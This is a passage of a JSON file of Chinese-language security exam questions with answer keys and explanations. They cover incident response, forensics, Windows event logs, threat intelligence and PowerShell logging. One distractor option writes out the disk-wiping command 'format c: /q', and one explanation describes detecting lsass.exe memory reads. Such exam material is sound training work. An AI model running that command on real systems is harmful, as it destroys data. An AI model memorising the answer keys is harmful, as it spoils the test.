            "title": "選項辨析",
            "content": "(A) 正確，私鑰硬體防篡改且不可匯出。(B) 荒謬。(C) 需晶片接觸或 NFC 讀卡機制。(D) 嚴重違反密碼原則。"
          },
          {
            "title": "集保實務連結",
            "content": "集保針對核心系統維運與關鍵交易授權，全面要求使用專屬實體智慧卡進行雙因子認證。"
          }
        ]
      }
    },
    {
      "id": 60,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "社交工程防護",
      "stem": "為防止攻擊者利用「自助手動重設密碼 (Self-Service Password Reset, SSPR)」作為身分竊取的破口，企業在實施 SSPR 時應採取的最佳資安配置為何？",
      "options": [
        {
          "label": "A",
          "text": "允許使用者僅輸入自己的員工工號即可在網際網路上任意變更密碼"
        },
        {
          "label": "B",
          "text": "強制要求至少驗證兩種以上的不同非密碼因子（如 Authenticator App + 註冊之公務手機短訊，或 FIDO2 金鑰），並即時寄發變更通知至備用聯絡管道"
        },
        {
          "label": "C",
          "text": "將所有員工的密碼重設問題統一設定為「你的公司名稱為何？」"
        },
        {
          "label": "D",
          "text": "重設完成後自動將新密碼公布在公司公開入口網站"
        }
      ],
      "answer": "B",
      "analysis": "SSPR 若缺乏足夠安全強度，易淪為攻擊者重設他人密碼的攻擊途徑；採用多重非對稱驗證與即時通報是防護金律。",
      "detailedExplanation": {
        "keyConcept": "SSPR 安全實施要點",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "包含：限制僅能由合規設備發起、結合條件式存取限制可疑 IP、強制二次確認並防止連續重設。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 單一工號極易被社交工程刺探。(B) 正確，多因子驗證 + 即時通知防偽冒。(C) 弱提示問題易遭猜測。(D) 洩密行為。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在配置 SSPR 時設定最高安全防護門檻，並結合 SOC 異常重設監控，杜絕帳號劫持。"
          }
        ]
      }
    },
    {
      "id": 61,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "事件應變 (IR)",
      "stem": "根據美國 NIST SP 800-61 r2《電腦安全事件處理手冊》，資安事件應變生命週期依序分為哪四大階段？",
      "options": [
        {
          "label": "A",
          "text": "準備 -> 偵測與分析 -> 圍堵、根除與復原 -> 事後檢討 (Post-Incident Activity)"
        },
        {
          "label": "B",
          "text": "忽略告警 -> 拔掉電源 -> 重新安裝 -> 宣告結案"
        },
        {
          "label": "C",
          "text": "採購新設備 -> 召開記者會 -> 指責員工 -> 銷毀硬碟"
        },
        {
          "label": "D",
          "text": "撰寫公文 -> 送交立法院 -> 等待覆核 -> 停止營運"
        }
      ],
      "answer": "A",
      "analysis": "NIST SP 800-61 是全球資安界奉為圭臬的事件處理框架，強調循環精進與標準化流程。",
      "detailedExplanation": {
        "keyConcept": "NIST SP 800-61 事件應變生命週期",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "四大階段環環相扣：準備（建立流程工具與團隊）、偵測與分析（判別真實事件）、圍堵根除復原（止血與重回正軌）、事後檢討（經驗回饋改善）。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，標準四階段。(B)(C)(D) 完全違背資安應變手冊規範。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安事件應變小組 (CSIRT) 運作手冊完全對標 NIST SP 800-61 標準建立 SOP。"
          }
        ]
      }
    },
    {
      "id": 62,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "數位鑑識 (Forensics)",
      "stem": "根據 RFC 3227 數位鑑識取證原則，在調查受害主機時，資安人員應依據「證據揮發性順序 (Order of Volatility)」優先收集最易遺失的數據。下列優先收集順序何者最正確？",
      "options": [
        {
          "label": "A",
          "text": "暫存器與快取 (CPU Registers/Cache) -> 實體記憶體 (RAM) -> 網路狀態與執行中行程 -> 本機硬碟檔案 -> 備份磁帶"
        },
        {
          "label": "B",
          "text": "遠端備份磁帶 -> 倉儲光碟片 -> 本機硬碟 -> 實體記憶體"
        },
        {
          "label": "C",
          "text": "印表機紙張 -> 辦公室白板 -> 實體機殼 -> 電源供應器"
        },
        {
          "label": "D",
          "text": "直接重開機再開始查看資源回收筒"
        }
      ],
      "answer": "A",
      "analysis": "揮發性順序原則：生命週期最短、一旦斷電即刻煙消雲散的數據必須最優先擷取（CPU -> RAM -> Network/Process -> Disk -> Archival Media）。",
      "detailedExplanation": {
        "keyConcept": "數位鑑識揮發性順序 (RFC 3227)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "未拔電擷取 RAM 記憶體可獲取解密金鑰、未落盤惡意代碼與即時網路連線，若先關機將永遠喪失核心鑑識價值。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，由極短暫態到持久儲存。(B) 顛倒順序。(C)(D) 破壞現場或無鑑識價值。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在執行端點鑑識時，第一步標準動作為遠端發動 EDR Live Response 或載入記憶體傾印工具獲取 RAM 映像檔。"
          }
        ]
      }
    },
    {
      "id": 63,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "數位鑑識 (Forensics)",
      "stem": "資安人員獲取受害主機的實體記憶體傾印檔（Memory Dump）後，常使用下列哪一款國際知名的開源框架進行行程樹、網路連線與注入代碼分析？",
      "options": [
        {
          "label": "A",
          "text": "Volatility Framework"
        },
        {
          "label": "B",
          "text": "Microsoft Word"
        },
        {
          "label": "C",
          "text": "Adobe Photoshop"
        },
        {
          "label": "D",
          "text": "VLC Media Player"
        }
      ],
      "answer": "A",
      "analysis": "Volatility 是記憶體鑑識的權威工具，提供 `pslist`, `pstree`, `netscan`, `malfind`, `cmdline` 等豐富外掛模組，深入透視惡意程式記憶體寄生痕跡。",
      "detailedExplanation": {
        "keyConcept": "Volatility 記憶體鑑識分析技術",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "透過 Volatility 可直接從看似無異狀的 svchost.exe 中提取出攻擊者隱藏的 Cobalt Strike Beacon 反向連線 Shellcode。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，記憶體鑑識專用框架。(B) 文書編輯。(C) 影像處理。(D) 影音播放。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安鑑識實驗室備妥 Volatility 分析腳本庫，支援重大資安事件之深度逆向。"
          }
        ]
      }
    },
    {
      "id": 64,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "日誌分析與稽核",
      "stem": "在 Windows 安全性事件日誌中，下列哪一個事件識別碼（Event ID）代表「使用者帳號登入成功」？",
      "options": [
        {
          "label": "A",
          "text": "4624"
        },
        {
          "label": "B",
          "text": "4625"
        },
        {
          "label": "C",
          "text": "1102"
        },
        {
          "label": "D",
          "text": "7045"
        }
      ],
      "answer": "A",
      "analysis": "Windows Event ID 核心對照：4624 = 登入成功；4625 = 登入失敗；4672 = 特權指派；4720 = 帳號建立；1102 = 稽核日誌遭清除；7045 = 新增服務。",
      "detailedExplanation": {
        "keyConcept": "Windows 安全事件識別碼 (Security Event IDs)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "分析 4624 時需特別注意 Logon Type 欄位，以判別是本機鍵盤登入、網路芳鄰存取或遠端桌面連線。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，4624 登入成功。(B) 4625 為登入失敗。(C) 1102 為日誌清空。(D) 7045 為服務安裝。"
          },
          {
            "title": "集保實務連結",
            "content": "集保 SIEM 建立 4624 關聯規則，針對非上班時間或異常來源 IP 之成功登入即刻告警。"
          }
        ]
      }
    },
    {
      "id": 65,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "日誌分析與稽核",
      "stem": "分析 Windows Event ID 4624（登入成功）時，若其「Logon Type（登入類型）」數值為「10」，代表該連線是由下列何種方式發起？",
      "options": [
        {
          "label": "A",
          "text": "本機鍵盤與螢幕互動式登入 (Interactive, Logon Type 2)"
        },
        {
          "label": "B",
          "text": "網路共享連線 (Network share / SMB, Logon Type 3)"
        },
        {
          "label": "C",
          "text": "遠端桌面連線 (RemoteInteractive / RDP, Terminal Services)"
        },
        {
          "label": "D",
          "text": "系統服務啟動 (Service, Logon Type 5)"
        }
      ],
      "answer": "C",
      "analysis": "Logon Type 10 代表 RemoteInteractive，即標準的 Windows 遠端桌面連線 (RDP)；Logon Type 2 為本機直接登入；Logon Type 3 為網路連線（如 net use 存取資料夾）。",
      "detailedExplanation": {
        "keyConcept": "Windows 登入類型 (Logon Types) 解析",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "當端點出現大量異常 Logon Type 10 紀錄時，通常意味著攻擊者正透過 RDP 進行橫向移動或暴力破解成功。"
          },
          {
            "title": "選項辨析",
            "content": "(A) Type 2。(B) Type 3。(C) 正確，Logon Type 10 為 RDP 遠端桌面。(D) Type 5。"
          },
          {
            "title": "集保實務連結",
            "content": "集保嚴格限制 OA 端點間的 RDP 連線，一旦出現非管理堡壘機發起的 Type 10 即列為威脅事件。"
          }
        ]
      }
    },
    {
      "id": 66,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "磁碟鑑識 (Forensics)",
      "stem": "在 NTFS 檔案系統鑑識中，紀錄了硬碟上所有檔案與目錄的中繼資料（Metadata，包含檔案名稱、大小、屬性與四個關鍵時間戳 $STANDARD_INFORMATION 和 $FILE_NAME）的核心結構為？",
      "options": [
        {
          "label": "A",
          "text": "主要開機紀錄 (MBR)"
        },
        {
          "label": "B",
          "text": "主檔案表格 (Master File Table, $MFT)"
        },
        {
          "label": "C",
          "text": "資源回收筒清單"
        },
        {
          "label": "D",
          "text": "虛擬記憶體分頁檔 (pagefile.sys)"
        }
      ],
      "answer": "B",
      "analysis": "$MFT 是 NTFS 的心臟，每個檔案在 $MFT 均有 1024 位元組的記錄項，資安鑑識人員藉此可還原出檔案被建立、修改、存取或偽造時間戳（Timestomping）的真相。",
      "detailedExplanation": {
        "keyConcept": "NTFS $MFT 鑑識技術與時間戳分析",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "Timestomping 攻擊通常僅竄改 $STANDARD_INFORMATION，但在 $FILE_NAME 屬性中通常會保留真實時間戳，比對兩者差異即可識破偽造。"
          },
          {
            "title": "選項辨析",
            "content": "(A) MBR 為分區開機引導。(B) 正確，$MFT 主檔案表格。(C) 僅為應用層路徑。(D) 虛擬記憶體轉存。"
          },
          {
            "title": "集保實務連結",
            "content": "集保鑑識專案中使用 MFTECmd 等專業工具解析受害主機 $MFT，精確重建攻擊者活動時間軸 (Timeline)。"
          }
        ]
      }
    },
    {
      "id": 67,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點鑑識 (Forensics)",
      "stem": "Windows 系統為了優化應用程式啟動效能，會在 `C:\\Windows\\Prefetch` 目錄下產生副檔名為 `.pf` 的預先擷取檔。在資安鑑識上，Prefetch 檔案能提供何種關鍵數位證據？",
      "options": [
        {
          "label": "A",
          "text": "證明該執行檔確實曾在該主機上被執行過、其最後執行的精確時間戳、執行總次數以及該程式載入的相關 DLL 檔案清單"
        },
        {
          "label": "B",
          "text": "自動錄製使用者在執行該軟體時的視訊鏡頭畫面"
        },
        {
          "label": "C",
          "text": "永久備份該軟體所有原始原始程式碼檔案"
        },
        {
          "label": "D",
          "text": "將所有執行檔自動轉換為手機 App 格式"
        }
      ],
      "answer": "A",
      "analysis": "即使攻擊者在入侵後手動將惡意二進位檔案自硬碟刪除，Prefetch 檔案仍會保留該程式名稱、執行次數與最近執行時間，成為鐵證。",
      "detailedExplanation": {
        "keyConcept": "Windows Prefetch 檔案鑑識價值",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "Windows 10/11 支援記錄多達最近 8 次的執行時間戳，是證明「惡意程式有無在端點成功被點開跑過」的最強證據之一。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，提供執行歷程與載入相依模組之精確證明。(B)(C)(D) 與系統功能不符。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在研判同仁是否誤點釣魚附件時，優先透過 Prefetch 紀錄核實該未知程式是否有實際執行行為。"
          }
        ]
      }
    },
    {
      "id": 68,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點鑑識 (Forensics)",
      "stem": "攻擊者常在執行完後門程式後立即將其刪除以湮滅證據。鑑識人員除檢查 Prefetch 外，還可分析 Windows 應用程式相容性快取，下列哪兩個中繼資料庫可追蹤即使檔案已遭刪除的歷史執行記錄？",
      "options": [
        {
          "label": "A",
          "text": "Shimcache (AppCompatCache) 與 Amcache.hve"
        },
        {
          "label": "B",
          "text": "Internet Explorer 捷徑與桌面壁紙"
        },
        {
          "label": "C",
          "text": "微軟正版授權認證檔"
        },
        {
          "label": "D",
          "text": "電腦喇叭音量設定檔"
        }
      ],
      "answer": "A",
      "analysis": "Shimcache (位於 SYSTEM 機碼) 與 Amcache.hve (位於 Windows\\appcompat\\Programs) 由作業系統維護，詳細記錄檔案完整路徑、大小、最後修改時間及 SHA-1 雜湊，即使檔案被刪除依然長存。",
      "detailedExplanation": {
        "keyConcept": "Shimcache 與 Amcache 深度鑑識",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "資安人員利用 AppCompatCacheParser 等工具萃取紀錄，可快速還原駭客放置於暫存目錄 (Temp) 後又迅速抹除的後門軌跡。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，經典兩大應用程式相容性快取鑑識庫。(B)(C)(D) 無法提供執行軌跡。"
          },
          {
            "title": "集保實務連結",
            "content": "集保端點自動化事件收集指令碼將 Shimcache 與 Amcache 列為核心取證標的。"
          }
        ]
      }
    },
    {
      "id": 69,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "資安情資 (CTI)",
      "stem": "在國際資安威脅情資（Cyber Threat Intelligence）交換標準中，用以結構化表達攻擊者指標、動機、攻擊鏈與防護措施的標準語言與通訊協定組合為？",
      "options": [
        {
          "label": "A",
          "text": "STIX (結構化威脅資訊表達) 與 TAXII (情報自動化交換信任應用協定)"
        },
        {
          "label": "B",
          "text": "HTML 與 CSS"
        },
        {
          "label": "C",
          "text": "MP3 與 MP4"
        },
        {
          "label": "D",
          "text": "PDF 與 DOCX"
        }
      ],
      "answer": "A",
      "analysis": "STIX/TAXII 是全球資安聯防與金融 ISAC 情報共享的通用標準，能讓不同廠商的 EDR、SIEM 與防火牆即時且自動化匯入最新情資防禦規則。",
      "detailedExplanation": {
        "keyConcept": "STIX 與 TAXII 情資共享標準",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "STIX 定義了 IoC、攻擊手法、威脅組織等物件關聯 (JSON 格式)；TAXII 是基於 HTTPS 的傳輸協定，支援訂閱與推播最新威脅源。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，STIX/TAXII 標準組合。(B) 網頁呈現。(C) 多媒體格式。(D) 文件格式。"
          },
          {
            "title": "集保實務連結",
            "content": "臺灣集保結算所之威脅情資平台直接介接 F-ISAC (金融資安資訊分享中心) 的 TAXII 伺服器，自動化導入最新惡意 IP 與 Hash。"
          }
        ]
      }
    },
    {
      "id": 70,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "威脅搜捕 (Hunting)",
      "stem": "「主動式威脅搜捕（Proactive Threat Hunting）」與「傳統被動式資安監控」最大的本質區別為何？",
      "options": [
        {
          "label": "A",
          "text": "被動監控僅等待已知簽章或既有告警觸發；威脅搜捕則預設內部網絡已被滲透 (Assume Breach)，由分析師依據特定假設主動深入日誌與端點尋找未知潛伏威脅"
        },
        {
          "label": "B",
          "text": "威脅搜捕是指每天寄發電子郵件詢問所有員工有沒有看到駭客"
        },
        {
          "label": "C",
          "text": "威脅搜捕會關閉所有防火牆並邀請駭客攻擊以做測試"
        },
        {
          "label": "D",
          "text": "被動監控只有在週末進行，威脅搜捕只有在放假時進行"
        }
      ],
      "answer": "A",
      "analysis": "威脅搜捕依循「假設導向 (Hypothesis-driven)」流程，專門揪出躲過防毒與 SIEM 規則的高階 APT 攻擊與未知零日威脅。",
      "detailedExplanation": {
        "keyConcept": "主動式威脅搜捕 (Threat Hunting) 核心哲理",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "分析師利用端點遙測數據與 MITRE ATT&CK 矩陣，尋找無檔案惡意行為、異常特權提升或隱蔽 C2 通道。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，清楚闡明主動假設與被動告警之關鍵差異。(B)(C)(D) 與專業定義相悖。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安團隊定期實施主動威脅搜捕作業，驗證 OA 與核心環境無潛伏攻擊者。"
          }
        ]
      }
    },
    {
      "id": 71,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "資安自動化 (SOAR)",
      "stem": "在現代安全性維運中心（SOC）架構中，SOAR（安全性協調、自動化與回應）平台相較於傳統 SIEM，其最核心的突破在於？",
      "options": [
        {
          "label": "A",
          "text": "能夠整合跨資安產品之劇本（Playbooks），實現告警自動化調查、富化（Enrichment）與毫秒級阻斷回應"
        },
        {
          "label": "B",
          "text": "只能在單機電腦上列印報表"
        },
        {
          "label": "C",
          "text": "完全淘汰所有資安分析師並將公司所有資料庫上傳至暗網"
        },
        {
          "label": "D",
          "text": "只能監控辦公室室內溫度與濕度"
        }
      ],
      "answer": "A",
      "analysis": "SOAR 串接 EDR、防火牆、郵件閘道與威脅情資，在接收到 SIEM 告警時自動完成 IP 反查、釣魚信隔離與端點封鎖，大幅釋放人力並縮減回應時間 (MTTR)。",
      "detailedExplanation": {
        "keyConcept": "SOAR 平台與自動化劇本 (Playbook)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "例如：「偵測到高危釣魚 -> SOAR 自動自全體同仁信箱撤回該郵件 -> 於防火牆封鎖外連 URL -> 於 EDR 隔離已點擊端點」，全程數秒完成。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，劇本自動化與跨系統協同處置。(B)(C)(D) 與 SOAR 定義無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保導入 SOAR 機制，對於重複性高的釣魚事件與異常登入實現即時自動化止血。"
          }
        ]
      }
    },
    {
      "id": 72,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "威脅指標 (IoC)",
      "stem": "資安專家 David Bianco 提出的「金字塔痛苦指標（The Pyramid of Pain）」中，將防守方所辨識的入侵指標（IoC）依據「一旦被防守方偵測阻斷，會帶給攻擊者多大的痛苦代價」進行分層。底層最容易被攻擊者隨意變更的是？",
      "options": [
        {
          "label": "A",
          "text": "雜湊值 (Hash Values，如 MD5, SHA-256)"
        },
        {
          "label": "B",
          "text": "IP 位址 (IP Addresses)"
        },
        {
          "label": "C",
          "text": "網域名稱 (Domain Names)"
        },
        {
          "label": "D",
          "text": "戰術、技術與程序 (TTPs)"
        }
      ],
      "answer": "A",
      "analysis": "金字塔痛苦指標由下至上依序為：Hash values (最簡單/毫無痛苦) -> IP Addresses -> Domain Names -> Network/Host Artifacts -> Tools -> TTPs (頂層/最痛苦)。",
      "detailedExplanation": {
        "keyConcept": "金字塔痛苦指標 (The Pyramid of Pain)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "攻擊者只要改動原始碼中一個位元組或重新編譯，雜湊值立刻徹底改變，故單靠 Hash 防禦的效益最低。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，Hash 是底層最廉價、易變更的指標。(B) 次底層。(C) 中間層。(D) 頂層最難變更。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在制定偵測規則時，盡量朝向 TTPs 行為導向偵測發展，而非單純依賴易被繞過的靜態 Hash。"
          }
        ]
      }
    },
    {
      "id": 73,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "威脅指標 (IoC)",
      "stem": "承上題，在「金字塔痛苦指標」頂端，若防守方能夠精確偵測並有效阻斷攻擊者的下列哪一項目標，將會迫使攻擊者必須重新研發攻擊策略甚至放棄攻擊，帶給其最巨大的痛苦？",
      "options": [
        {
          "label": "A",
          "text": "戰術、技術與程序 (TTPs, Tactics, Techniques, and Procedures)"
        },
        {
          "label": "B",
          "text": "單一惡意程式的 MD5 雜湊值"
        },
        {
          "label": "C",
          "text": "攻擊者臨時租用的免費動態 DNS 網址"
        },
        {
          "label": "D",
          "text": "某一台代理伺服器的暫態 IP 位址"
        }
      ],
      "answer": "A",
      "analysis": "TTPs 代表攻擊者的核心思維與行為習慣（如利用特定手法進行記憶體注入或 Kerberos 偽造）。阻斷 TTPs 等於廢掉攻擊者的武功，重新研發成本極為高昂。",
      "detailedExplanation": {
        "keyConcept": "TTPs 防禦的最高戰略價值",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "例如以行為特徵偵測「任何非系統行程試圖讀取 lsass.exe 記憶體」，不論攻擊者更換何種工具或檔名，該攻擊路徑均被徹底封死。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，TTPs 位於金字塔頂點。(B)(C)(D) 均為攻擊者分秒即可變更之低階指標。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所的 EDR 與 SOC 告警規則主要依據 MITRE ATT&CK TTPs 深度刻畫。"
          }
        ]
      }
    },
    {
      "id": 74,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "網路鑑識 (PCAP)",
      "stem": "資安人員在利用 Wireshark 分析可疑封包擷取檔（PCAP）時，欲過濾所有目的地通訊埠為 80 且帶有 HTTP GET 請求的封包，標準的顯示過濾語法（Display Filter）為下列何者？",
      "options": [
        {
          "label": "A",
          "text": "http.request.method == \"GET\" && tcp.port == 80"
        },
        {
          "label": "B",
          "text": "ping 127.0.0.1"
        },
        {
          "label": "C",
          "text": "select * from http where method = get"
        },
        {
          "label": "D",
          "text": "format c: /q"
        }
      ],
      "answer": "A",
      "analysis": "Wireshark 具備強大的布林運算與欄位過濾功能，`http.request.method == \"GET\"` 搭配 `tcp.port == 80` 能迅速鎖定端點網頁連線明細。",
      "detailedExplanation": {
        "keyConcept": "Wireshark 封包過濾語法實戰",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "透過檢視 HTTP 請求的 URI、User-Agent 與 Host 標頭，分析師能迅速確認端點是否正向 C2 控制站下載二階段惡意酬載。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，標準 Wireshark 過濾表達式。(B) 終端連線測試指令。(C) SQL 查詢語法。(D) 磁碟格式化指令。"
          },
          {
            "title": "集保實務連結",
            "content": "集保資安人員在處理異常外連告警時，使用封包分析技術還原端點連線通訊內容。"
          }
        ]
      }
    },
    {
      "id": 75,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "數位鑑識 (法律證據)",
      "stem": "在資安事件數位鑑識過程中，為確保所獲取的數位證據在未來司法訴訟中具備證據能力，必須嚴格落實「監管鏈（Chain of Custody）」，其核心實踐不包含下列何者？",
      "options": [
        {
          "label": "A",
          "text": "詳實記錄證據從獲取、傳輸、分析、保管到移交的每一位經手人、時間與地點"
        },
        {
          "label": "B",
          "text": "取證時第一時間計算原始硬碟或映像檔的加密雜湊值（如 SHA-256），並在後續分析時嚴格在複本上操作以確保雜湊比對一致"
        },
        {
          "label": "C",
          "text": "直接在被攻擊的主機上安裝多款遊戲以放鬆心情"
        },
        {
          "label": "D",
          "text": "使用專門之防寫設備（Write Blocker）確保證據母碟在讀取過程中絕對不被寫入任何新資料"
        }
      ],
      "answer": "C",
      "analysis": "數位證據極其脆弱，任何非必要的操作都會竄改硬碟時間戳與暫存資料，直接在現場主機操作遊戲等非業務行為嚴重破壞證據鏈完整性。",
      "detailedExplanation": {
        "keyConcept": "數位證據監管鏈 (Chain of Custody) 要求",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "監管鏈要求證據具備「真實性 (Authenticity)」與「完整性 (Integrity)」，由防寫設備複製雙份 Bit-stream 鏡像，計算 SHA-256 並填寫監管移交清冊。"
          },
          {
            "title": "選項辨析",
            "content": "(A)(B)(D) 均為法定數位鑑識核心規範。(C) 荒謬違反取證倫理行為。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在處理涉及內線交易或違法入侵事件時，嚴格遵循 ISO/IEC 27037 數位證據處理標準。"
          }
        ]
      }
    },
    {
      "id": 76,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "PowerShell 安全日誌",
      "stem": "為有效防範攻擊者透過 Base64 編碼、字串反轉或變數拼接等進階混淆技術隱匿惡意 PowerShell 指令，管理員應在 GPO 中強制開啟哪一項原則，以確保系統在執行腳本時自動解碼並將完整內容寫入事件日誌？",
      "options": [
        {
          "label": "A",
          "text": "開啟 PowerShell 腳本區塊記錄 (Turn on PowerShell Script Block Logging, Event ID 4104)"
        },
        {
          "label": "B",
          "text": "關閉所有事件檢視器"
        },
        {
          "label": "C",
          "text": "停用所有使用者的鍵盤輸入功能"
        },
        {
          "label": "D",
          "text": "將螢幕保護裝置改為氣泡"
        }
      ],
      "answer": "A",
      "analysis": "Script Block Logging (Event ID 4104) 會在 PowerShell 引擎解碼並準備執行該代碼塊的瞬間，將真實執行的明文腳本完整記錄，任何混淆手法均會原形畢露。",
      "detailedExplanation": {
        "keyConcept": "PowerShell Script Block Logging (Event ID 4104)",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "搭配 Module Logging 與 Transcription (文字記錄)，微軟提供三位一體的 PowerShell 完整可視性，是現代端點防禦的必備配置。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，破解腳本混淆的關鍵機制。(B)(C)(D) 與防護無關。"
          },
          {
            "title": "集保實務連結",
            "content": "集保結算所透過 GPO 強制派發 Script Block Logging 原則，確保所有端點執行之腳本均透明可查。"
          }
        ]
      }
    },
    {
      "id": 77,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "橫向移動偵測",
      "stem": "Windows Remote Management (WinRM) 服務是現代維運與橫向移動的重要通道。其未加密的 HTTP 預設連接埠與加密的 HTTPS 預設連接埠分別為何？",
      "options": [
        {
          "label": "A",
          "text": "HTTP 5985 / HTTPS 5986"
        },
        {
          "label": "B",
          "text": "HTTP 80 / HTTPS 443"
        },
        {
          "label": "C",
          "text": "HTTP 21 / HTTPS 22"
        },
        {
          "label": "D",
          "text": "HTTP 3389 / HTTPS 3390"
        }
      ],
      "answer": "A",
      "analysis": "WinRM 預設通訊埠為 TCP 5985 (HTTP) 與 TCP 5986 (HTTPS)；傳統 WinRM 早期版本曾使用 80/443 或 16992，但微軟已標準化為 5985/5986。",
      "detailedExplanation": {
        "keyConcept": "WinRM 通訊協定與防禦邊界",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "在 OA 端點環境中，除了特定的管理跳板機外，一般個人電腦之間應全面封鎖 5985 與 5986 埠，防止攻擊者發動 Invoke-Command 遠端擴散。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，WinRM 預設埠 5985/5986。(B) 標準 Web 埠。(C) FTP/SSH。(D) RDP。"
          },
          {
            "title": "集保實務連結",
            "content": "集保的主機防火牆嚴禁非維運網段對 OA 電腦發起 5985/5986 連線，徹底切斷 WinRM 橫向管道。"
          }
        ]
      }
    },
    {
      "id": 78,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "事件應變 (根除階段)",
      "stem": "在 NIST 資安事件應變流程的「根除 (Eradication)」階段中，資安團隊的核心任務為下列何者？",
      "options": [
        {
          "label": "A",
          "text": "徹底清除惡意軟體組件、停用或刪除遭入侵之特權帳號、撤回被竊取之 Kerberos 票據與證書，並全面修補被利用之進入點弱點"
        },
        {
          "label": "B",
          "text": "僅將受害主機重新開機一次便立刻開放對外營業"
        },
        {
          "label": "C",
          "text": "向攻擊者支付巨額加密貨幣贖金並簽署和解協議"
        },
        {
          "label": "D",
          "text": "對所有被加密的檔案視而不見"
        }
      ],
      "answer": "A",
      "analysis": "根除階段在於「徹底將攻擊者趕出內部網路並封堵破口」，若未完成根除便倉促復原系統，攻擊者將利用潛伏後門再次發動二次毀滅性打擊。",
      "detailedExplanation": {
        "keyConcept": "事件應變根除 (Eradication) 實務要件",
        "steps": [
          {
            "title": "觀念剖析",
            "content": "包括：輪更 KRBTGT 金鑰兩次、清查所有註冊表持久化與 WMI 訂閱、更新全體網域使用者密碼並強制派送 CVE 安全補丁。"
          },
          {
            "title": "選項辨析",
            "content": "(A) 正確，全面拔除攻擊威脅與補強破口。(B) 鴕鳥心態，後門仍存。(C) 違反金融資安政策。(D) 荒謬。"
          },
          {
            "title": "集保實務連結",
            "content": "集保在資安應變手冊中明訂根除檢查清單 (Eradication Checklist)，經資安長與架構主管複核簽署後始得進入復原程序。"
          }
        ]
      }
    },
    {
      "id": 79,
      "type": "mcq",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "事件應變 (復原階段)",
      "stem": "在資安事件復原（Recovery）階段，將受影響系統重新放行至正式生產環境時，下列何種做法最符合安全原則？",
      "options": [
        {
          "label": "A",
          "text": "階段性（Phased）逐步切換上線，優先恢復核心業務，並對上線系統實施加強式遙測監控（Enhanced Monitoring）至少數週"
        },
        {
          "label": "B",
          "text": "一次性將所有主機全面敞開並關閉所有日誌記錄"
        },
        {
          "label": "C",
          "text": "禁止任何備份資料回存"
        },
        {
          "label": "D",
          "text": "直接宣佈永久不再使用任何電腦系統"
        }
      ],
      "answer": "A",
      "analysis": "復原不能操之過急，透過分階段切換、嚴格驗證備份完整性並開啟增強型日誌與網路流量監控，能及時察覺攻擊者是否有殘留或試圖反撲。",
      "detailedExplanation": {
        "keyConcept": "安全復原 (Secure Recovery) 流程",
        "steps": [
          {
            "title": "觀念剖析",
